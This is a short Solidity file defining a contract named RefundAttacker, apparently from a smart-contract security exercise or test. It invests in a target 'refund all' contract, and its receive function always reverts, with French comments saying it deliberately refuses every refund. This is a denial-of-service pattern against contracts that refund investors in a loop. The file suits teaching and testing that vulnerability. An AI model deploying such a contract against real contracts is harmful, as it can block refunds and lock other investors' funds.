// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IRefundAll {
    function invest() external payable;
}

contract RefundAttacker {
    function invest(address target) external payable {
        IRefundAll(target).invest{value: msg.value}();
    }

    // Refuse volontairement tous les remboursements
    receive() external payable {
        revert("Je refuse le remboursement");
    }
}